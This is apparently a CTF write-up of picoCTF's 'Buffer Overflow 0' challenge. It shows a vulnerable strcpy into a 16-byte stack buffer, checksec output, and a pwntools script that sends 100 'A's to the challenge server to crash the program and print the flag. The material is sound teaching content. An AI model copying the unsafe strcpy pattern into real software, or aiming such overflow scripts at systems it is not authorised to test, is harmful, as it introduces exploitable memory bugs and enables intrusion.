# Buffer Overflow 0

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8EC55EF735009F49`
> Repository: RazEini/ctf-writeups
> Original path: picoCTF/Binary_Exploitation/buffer overflow 0/README.md
> Source: https://github.com/RazEini/ctf-writeups/blob/3e5ab2932b4f6d8cd37897816fa662f4bfaa7b40/picoCTF/Binary_Exploitation/buffer%20overflow%200/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** picoCTF informational
**Difficulty:** easy

## Description

The challenge presents a simple 64-bit C binary vulnerable to a buffer overflow. The goal is to overflow a stack buffer to trigger a segmentation fault (SIGSEGV), which activates a signal handler that prints the flag.

## Concept

Inspecting the provided source code (vuln.c) reveals the use of the unsafe strcpy() function: The program catches SIGSEGV signals with a custom handler that automatically reads and displays flag.txt upon a crash.

## Objective

Reproduce the documented solution for Buffer Overflow 0 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Vulnerability Analysis
- Mitigations & Binary Protections
- Exploit Script (`solve.py`)
- Exploit Script (`solve.py`) (command 2)

## Tools

python, pwntools, gdb, checksec

## Phases

### analysis: Vulnerability Analysis

Inspecting the provided source code (vuln.c) reveals the use of the unsafe strcpy() function: The program catches SIGSEGV signals with a custom handler that automatically reads and displays flag.txt upon a crash.

```c
void vuln(char *input){
    char buf2[16];
    strcpy(buf2, input);
}
```

**Expected:** reveals the use of the unsafe strcpy() function: The program catches SIGSEGV signals with a custom handler that automatically reads and displays flag.

### analysis: Mitigations & Binary Protections

Crash Threshold: Since buf2 is allocated 16 bytes on the stack, any input exceeding ~24–32 bytes (accounting for compiler alignment padding and the Saved RBP) overwrites the return address, causing an invalid memory access on ret and raising SIGSEGV.

```bash
gdb ./vuln
gef> checksec
[+] checksec for './vuln'
Canary        : ✘  # No stack canary, allowing trivial buffer overrun
NX            : ✔  # Non-Executable stack (not an issue since we only need a crash)
PIE           : ✔  # Enabled, but irrelevant as no address targeting is required
```

**Expected:** return address, causing an invalid memory access on ret and raising SIGSEGV.

### exploitation: Exploit Script (`solve.py`)

Perform the documented Exploit Script (`solve.py`) step.

```python
from pwn import *

# Allows running locally ($python3 solve.py LOCAL) or remotely ($ python3 solve.py)
if args.LOCAL:
    r = process('./vuln')
else:
    # Update host and port according to the active instance
    r = remote('saturn.picoctf.net', 64884)

# Generate payload long enough to cause a crash (100 'A's)
payload = b'A' * 100
# Wait for prompt and send the payload
r.recvuntil(b'Input: ')
r.sendline(payload)
# Receive and display the flag triggered by SIGSEGV
print(r.recvall().decode())
```

### exploitation: Exploit Script (`solve.py`) (command 2)

Perform the documented Exploit Script (`solve.py`) step.

```bash
# Run against remote server
python3 solve.py

# Run locally
python3 solve.py LOCAL
```

## Lessons Learned

- Unsafe functions such as gets() and strcpy() perform no bounds checking and should never be used in secure code; use fgets() or strncpy() instead.
- Some CTF challenges don't require controlling execution flow directly, only corrupting memory enough to trigger a fault handler.
- Writing an exploit script even for trivial overflows builds consistent tooling and automation habits.

## Source

- Repository: `RazEini/ctf-writeups`
- Path: `picoCTF/Binary_Exploitation/buffer overflow 0/README.md`
- Commit: `3e5ab2932b4f6d8cd37897816fa662f4bfaa7b40`
- URL: https://github.com/RazEini/ctf-writeups/blob/3e5ab2932b4f6d8cd37897816fa662f4bfaa7b40/picoCTF/Binary_Exploitation/buffer%20overflow%200/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
